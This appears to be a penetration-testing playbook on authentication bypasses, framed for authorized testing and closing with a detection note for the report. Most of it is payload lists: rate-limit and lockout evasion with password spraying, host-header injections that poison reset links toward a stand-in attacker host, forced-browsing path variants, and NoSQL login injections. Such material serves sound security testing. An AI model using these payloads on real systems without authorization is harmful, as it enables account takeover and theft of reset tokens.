# Lockout / Reset-Poisoning / Filter Bypass Playbook — `godmode-auth-bypass`

Each bypass is tied to the control it defeats and the observable it leaves. Authorized testing only; stay within agreed rate/lockout limits and prefer logic flaws over brute force.

---

## 1. Rate-limit bypass (summary; canonical ladder in `godmode-api-abuse`)

The full ladder lives in the `bypasses.md` of `godmode-api-abuse`. For login, OTP and reset throttles, check these first:

- limiter keyed on source IP but trusting a client header (`X-Forwarded-For` and friends): one value per request;
- limiter keyed on the exact username string: case and format variants that the backend normalises to the same account;
- counter not written atomically: single-packet race (see `godmode-race-condition`);
- budget reset by a sibling action (`/resend`, restarting the flow).

## 2. Lockout bypass

```text
# Prefer SPRAY (one password, many users) over BRUTE (one user, many passwords):
- per-account lockout never triggers with one attempt per account
- respect lockout windows; spread across time
# Lockout-as-oracle: if lockout only fires for valid users, it leaks username validity.
# Pre-lockout window: many products allow N-1 attempts before locking; use N-1 per account per window.
```

## 3. Host-header reset-poisoning bypasses

```text
# When the app sanitizes Host but trusts a forwarding header (or vice-versa):
Host: attacker.oast
X-Forwarded-Host: attacker.oast
X-Forwarded-Host: target, attacker.oast          # list -> last wins in some stacks
X-Host: attacker.oast     X-Forwarded-Server: attacker.oast
Host: target:@attacker.oast     Host: target.attacker.oast
Host: attacker.oast           (absolute-URI request line)  GET https://target/... with Host: attacker.oast
# Dangling: Host: target\n X-Forwarded-Host: attacker.oast (CRLF where unfiltered)
# Confirm the SPOOFED host actually appears in the generated reset link before claiming impact.
# Framework tell: Flask url_for(_external=True) without SERVER_NAME (CVE-2025-61132-class).
```

## 4. Forced-browsing / access-control bypasses

```text
# Path/case/encoding to dodge a path-based gate:
/ADMIN  /Admin  /admin/  /admin/.  /admin%20  /admin%09  /admin#  /admin?  /./admin  //admin
/%2e/admin  /admin/..;/admin  /app/..%2fadmin  /%2561dmin (double-encode)
# Override headers:
X-Original-URL: /admin   X-Rewrite-URL: /admin   X-Override-URL: /admin
# Verb tampering: GET-gated -> POST/HEAD/PUT/OPTIONS; X-HTTP-Method-Override: GET
```

## 5. Credential-filter / WAF bypasses (login payloads)

```text
# These flaws are logic-based; the "bypass" is the untrusted transition, not an encoding.
# Where a WAF blocks SQLi/NoSQL in login, see godmode-sqli/bypasses.md; the auth sink is the same.
# NoSQL operator injection past form parsers: username[$ne]=x&password[$ne]=x  |  {"password":{"$gt":""}}
```

## Detection note (for the report)
Tie the working bypass to the missing control: counter keyed on a spoofable header/string, lockout absent or only-for-valid-users, reset link built from a request header, post-auth path reachable without a session, mass-assignment field accepted. Note whether the client's monitoring saw the per-password fan-out, the forwarding-header rotation, or the race. A silent bypass that the SOC didn't flag *is* part of the finding.
